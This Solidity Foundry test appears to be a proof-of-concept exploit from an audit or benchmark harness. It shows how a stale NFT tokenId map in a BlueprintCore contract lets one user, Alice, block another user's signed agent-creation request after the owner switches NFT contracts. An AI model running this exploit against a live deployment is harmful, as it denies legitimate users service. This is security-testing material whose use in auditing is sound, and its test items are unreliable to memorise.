// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L09_r1 is ExhibitHarness {
    MockERC721 nftOld;
    MockERC721 nftNew;
    address alice;
    address bob;
    address charlie;
    address relayer;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        alice = vm.addr(0xA11CE);
        bob = vm.addr(0xB0B);
        charlie = vm.addr(0xC4A1);
        relayer = address(0xCAFE);

        nftOld = new MockERC721();
        nftNew = new MockERC721();

        blueprint.setNFTContractAddress(address(nftOld));
        nftOld.mint(alice, 4);
        nftOld.mint(charlie, 6);
        nftNew.mint(bob, 4);

        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));

        // Before probe: Charlie creates an agent with tokenId 6 on the old NFT contract.
        bytes memory dataBefore = _buildCreateAgentWithSigData(
            bytes32(uint256(1)), "proposal", address(0), "app.crestal.network", 6, 0xC4A1
        );
        vm.prank(relayer);
        bool okBefore = _probe("createAgentWithSigWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Alice marks tokenId 4 as Pickup on the old NFT contract.
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal", address(0), "app.crestal.network", 4);

        // Bob signs his request before the owner switches the NFT contract.
        bytes memory dataAfter = _buildCreateAgentWithSigData(
            bytes32(uint256(3)), "proposal", address(0), "app.crestal.network", 4, 0xB0B
        );

        // Owner switches the NFT contract to the new one.
        blueprint.setNFTContractAddress(address(nftNew));

        // After probe: relayer submits Bob's signature; should revert due to stale tokenId map.
        vm.prank(relayer);
        bool okAfter = _probe("createAgentWithSigWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe succeeded");

        assertEq(
            uint256(blueprint.nftTokenIdMap(4)),
            uint256(BlueprintCore.Status.Pickup),
            "tokenId not marked Pickup"
        );
    }

    function _buildCreateAgentWithSigData(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorker,
        string memory serverURL,
        uint256 tokenId,
        uint256 pk
    ) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector,
            projectId,
            base64Proposal,
            privateWorker,
            serverURL,
            sig,
            tokenId
        );
    }
}
